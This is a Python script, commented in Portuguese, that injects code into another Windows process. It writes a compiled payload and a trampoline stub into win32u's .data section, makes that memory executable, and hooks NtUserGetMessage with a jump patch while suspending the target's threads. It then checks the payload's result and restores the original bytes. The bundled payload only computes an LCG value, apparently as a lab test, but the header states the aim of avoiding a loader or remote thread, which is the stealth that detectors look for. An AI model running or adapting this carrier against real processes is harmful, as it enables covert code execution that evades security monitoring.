#!/usr/bin/env python
# hook_p1d.py — E1: carrier dentro de win32u .data (sem loader, sem thread, sem contexto).
# hook E9 em win32u!NtUserGetMessage -> stub em .data que:
#   1) escreve marker1 0x12345678   2) chama o PAYLOAD COMPILADO (blob de hvlab_payload.dll)
#   3) grava o retorno em marker2   4) executa os 8 B roubados e volta por E9
# O payload e' um LCG de 64 passos: o valor lido de dentro e' conferido contra o mesmo LCG em Python.
import ctypes, ctypes.wintypes as w, json, sys, time

k32 = ctypes.WinDLL('kernel32', use_last_error=True)
u32 = ctypes.WinDLL('user32', use_last_error=True)
k32.OpenProcess.restype = ctypes.c_void_p
k32.OpenProcess.argtypes = [w.DWORD, w.BOOL, w.DWORD]
k32.CloseHandle.argtypes = [ctypes.c_void_p]
k32.ReadProcessMemory.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.POINTER(ctypes.c_size_t)]
k32.WriteProcessMemory.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.POINTER(ctypes.c_size_t)]
k32.VirtualProtectEx.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, w.DWORD, ctypes.POINTER(w.DWORD)]
k32.FlushInstructionCache.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t]

MARK = 0x12345678
STEAL = 8
SEED = 0x1122334455667788
MULT = 6364136223846793005
ADD = 1442695040888963407
PAYLOAD_HEX = ('b82000000049b8e9ad8f01a2985f6849b9326dba8411ee081a0f1f8000000000490fafd04903d1'
               '4883e80175f3488bc24885c97403488911c3')
PENDING = None

def lcg(seed, n=64):
    x = seed
    for _ in range(n):
        x = (x * MULT + ADD) & 0xFFFFFFFFFFFFFFFF
    return x

def read(h, va, n):
    b = (ctypes.c_ubyte * n)(); got = ctypes.c_size_t(0)
    if not k32.ReadProcessMemory(ctypes.c_void_p(h), ctypes.c_void_p(va), b, n, ctypes.byref(got)): return None
    return bytes(b[:got.value])

def write(h, va, data):
    got = ctypes.c_size_t(0)
    return bool(k32.WriteProcessMemory(ctypes.c_void_p(h), ctypes.c_void_p(va), data, len(data), ctypes.byref(got)))

def rd64(h, va):
    b = read(h, va, 8)
    return int.from_bytes(b, 'little') if b and len(b) == 8 else None

def prot(h, va, new):
    old = w.DWORD(0)
    ok = k32.VirtualProtectEx(ctypes.c_void_p(h), ctypes.c_void_p(va & ~0xFFF), 0x1000, new, ctypes.byref(old))
    return bool(ok), old.value

def rel32(src_next, dst):
    return (dst - src_next).to_bytes(4, 'little', signed=True)

class THREADENTRY32(ctypes.Structure):
    _fields_ = [('dwSize', w.DWORD), ('cntUsage', w.DWORD), ('th32ThreadID', w.DWORD),
                ('th32OwnerProcessID', w.DWORD), ('tpBasePri', ctypes.c_long),
                ('tpDeltaPri', ctypes.c_long), ('dwFlags', w.DWORD)]

def suspend_all(pid):
    """Suspende todas as threads do alvo (janela minima) para escrita atomica do patch."""
    snap = k32.CreateToolhelp32Snapshot(0x4, 0)
    if not snap or snap == w.HANDLE(-1).value:
        return []
    te = THREADENTRY32(); te.dwSize = ctypes.sizeof(te)
    ok = k32.Thread32First(w.HANDLE(snap), ctypes.byref(te)); hs = []
    while ok:
        if te.th32OwnerProcessID == pid:
            h = k32.OpenThread(0x0002, False, te.th32ThreadID)  # THREAD_SUSPEND_RESUME
            if h and k32.SuspendThread(w.HANDLE(h)) != 0xFFFFFFFF:
                hs.append(h)
            elif h:
                k32.CloseHandle(w.HANDLE(h))
        ok = k32.Thread32Next(w.HANDLE(snap), ctypes.byref(te))
    k32.CloseHandle(w.HANDLE(snap))
    return hs

def resume_all(hs):
    for h in hs:
        k32.ResumeThread(w.HANDLE(h))
        k32.CloseHandle(w.HANDLE(h))

def build(marker1, result_slot, marker2, payload_va, stolen, back, stub_va):
    s = b'\x49\xBB' + marker1.to_bytes(8, 'little')      # mov r11, marker1
    s += b'\xBA' + MARK.to_bytes(4, 'little')            # mov edx, MARK
    s += b'\x41\x89\x13'                                 # mov [r11], edx
    if not payload_va:
        s += b'\x49\xBB' + marker2.to_bytes(8, 'little')  # modo nocall: so' marca marker2
        s += b'\x41\xC7\x03\xEF\xBE\xAD\xDE'              # mov dword ptr [r11], 0xDEADBEEF
        s += stolen
        off = len(s)
        s += b'\xE9' + rel32(stub_va + off + 5, back)
        return s
    # preserva os 4 argumentos do syscall antes de usar rcx/rdx como argumentos do payload
    s += b'\x51\x52' + b'\x41\x50\x41\x51'               # push rcx; push rdx; push r8; push r9
    s += b'\x48\x83\xEC\x08'                             # sub rsp, 8 (alinha p/ call)
    s += b'\x48\xB9' + result_slot.to_bytes(8, 'little') # mov rcx, slot
    s += b'\x48\xBA' + SEED.to_bytes(8, 'little')        # mov rdx, seed
    s += b'\x48\xB8' + payload_va.to_bytes(8, 'little')  # mov rax, payload
    s += b'\xFF\xD0'                                     # call rax
    s += b'\x48\x83\xC4\x08'                             # add rsp, 8
    s += b'\x49\xBB' + marker2.to_bytes(8, 'little')     # mov r11, marker2
    s += b'\x49\x89\x03'                                 # mov [r11], rax
    s += b'\x41\x59\x41\x58' + b'\x5A\x59'               # pop r9; pop r8; pop rdx; pop rcx
    s += stolen
    off = len(s)
    s += b'\xE9' + rel32(stub_va + off + 5, back)
    return s

def run(pid, entry, page, watch_s=300, wait_ms=5000, poke_class=None, nocall=False, nosusp=False):
    global PENDING
    out = {'pid': pid, 'entry': '0x%X' % entry, 'page': '0x%X' % page}
    hp = k32.OpenProcess(0x1F0FFF, False, pid)
    if not hp: out['error'] = 'OpenProcess'; out['err'] = ctypes.get_last_error(); return out
    h = hp
    try:
        orig = read(h, entry, STEAL)
        out['bytes_antes'] = orig.hex() if orig else None
        if not orig or orig[:3] != b'\x4c\x8b\xd1' or orig[3] != 0xB8:
            out['error'] = 'PROLOGO_NAO_E_STUB'; return out
        marker1 = page + 0x600
        result_slot = page + 0x620
        marker2 = page + 0x640
        payload_va = 0 if nocall else page + 0x700
        stub_va = page + 0x800
        payload = bytes.fromhex(PAYLOAD_HEX)
        # .data ja' e' PAGE_READWRITE; escreve slots, payload e stub
        zero = b'\x00' * 8
        for slot in (marker1, result_slot, marker2):
            if not write(h, slot, zero): out['error'] = 'WRITE_SLOT'; return out
        if payload_va and not write(h, payload_va, payload): out['error'] = 'WRITE_PAYLOAD'; return out
        st = build(marker1, result_slot, marker2, payload_va, orig, entry + STEAL, stub_va)
        out.update({'marker1': '0x%X' % marker1, 'result_slot': '0x%X' % result_slot,
                    'marker2': '0x%X' % marker2, 'payload_va': '0x%X' % payload_va,
                    'stub_va': '0x%X' % stub_va, 'payload_len': len(payload), 'stub_len': len(st)})
        ok_s, old_s = prot(h, stub_va, 0x40)     # .data -> RWX (mesma pagina)
        ok_e, old_e = prot(h, entry, 0x40)
        out['prot'] = {'stub_ok': ok_s, 'entry_ok': ok_e, 'old_entry': old_e, 'old_stub': old_s}
        if not (ok_s and ok_e): out['error'] = 'VIRTUALPROTECT'; return out
        if not write(h, stub_va, st): out['error'] = 'WRITE_STUB'; return out
        patch = b'\xE9' + rel32(entry + 5, stub_va) + b'\x90' * (STEAL - 5)
        hs = [] if nosusp else suspend_all(pid)
        okp = write(h, entry, patch)
        resume_all(hs)
        out['threads_suspensas'] = len(hs)
        if not okp: out['error'] = 'WRITE_PATCH'; return out
        PENDING = {'pid': pid, 'entry': entry, 'orig': orig}
        k32.FlushInstructionCache(ctypes.c_void_p(h), ctypes.c_void_p(entry), STEAL)
        expect = lcg(SEED)
        out['lcg_esperado'] = '0x%X' % expect
        t0 = time.time(); m1 = m2 = rs = None
        hwnd = None
        if poke_class:
            u32.FindWindowW.restype = ctypes.c_void_p
            hwnd = u32.FindWindowW(poke_class.encode(), None)
            out['poke_hwnd'] = ('0x%X' % hwnd) if hwnd else None
        n = 0
        while (time.time() - t0) * 1000 < wait_ms:
            if hwnd and n % 4 == 0:
                u32.PostMessageW(ctypes.c_void_p(hwnd), 0, 0, 0)
            n += 1
            if m1 is None and rd64(h, marker1) == MARK: m1 = int((time.time() - t0) * 1000)
            v2 = rd64(h, marker2); vr = rd64(h, result_slot)
            if v2: m2 = v2
            if vr: rs = vr
            if m1 is not None and (m2 or rs): break
            time.sleep(0.01)
        out['marker1_ms'] = m1
        out['marker2'] = ('0x%X' % m2) if m2 else None
        out['result_slot'] = ('0x%X' % rs) if rs else None
        out['lcg_confere'] = (rs == expect)
        out['restore_write'] = None
        hs2 = [] if nosusp else suspend_all(pid)
        out['restore_write'] = write(h, entry, orig)
        resume_all(hs2)
        out['threads_suspensas_restore'] = len(hs2)
        k32.FlushInstructionCache(ctypes.c_void_p(h), ctypes.c_void_p(entry), STEAL)
        out['bytes_depois'] = (read(h, entry, STEAL) or b'').hex()
        out['restaurado'] = out['bytes_depois'] == orig.hex()
        PENDING = None
        prot(h, entry, old_e); prot(h, stub_va, old_s)
        out['processo_vivo'] = bool(k32.OpenProcess(0x1000, False, pid))
        if watch_s:
            t1 = time.time(); samples = []
            while (time.time() - t1) < watch_s:
                time.sleep(15)
                alive = bool(k32.OpenProcess(0x1000, False, pid))
                samples.append({'t_s': int(time.time() - t1), 'vivo': alive})
                if not alive: break
            out['watch_n'] = len(samples)
            out['watch_todos_vivos'] = all(s['vivo'] for s in samples)
            out['watch'] = samples
            out['vivo_no_fim'] = bool(k32.OpenProcess(0x1000, False, pid))
    finally:
        k32.CloseHandle(ctypes.c_void_p(h))
    return out

if __name__ == '__main__':
    pid = int(sys.argv[1]); entry = int(sys.argv[2], 16); page = int(sys.argv[3], 16)
    watch = int(sys.argv[4]) if len(sys.argv) > 4 else 300
    poke = sys.argv[5] if len(sys.argv) > 5 else None
    flags = [a for a in sys.argv[6:] if a]
    nocall = 'nocall' in flags
    nosusp = 'nosusp' in flags
    try:
        print(json.dumps(run(pid, entry, page, watch, poke_class=poke, nocall=nocall, nosusp=nosusp), ensure_ascii=False))
    finally:
        if PENDING:
            hh = k32.OpenProcess(0x1F0FFF, False, PENDING['pid'])
            if hh:
                got = ctypes.c_size_t(0)
                ok = k32.WriteProcessMemory(ctypes.c_void_p(hh), ctypes.c_void_p(PENDING['entry']),
                                            PENDING['orig'], len(PENDING['orig']), ctypes.byref(got))
                print(json.dumps({'RESTORE_APOS_EXCECAO': bool(ok)}))
                k32.CloseHandle(ctypes.c_void_p(hh))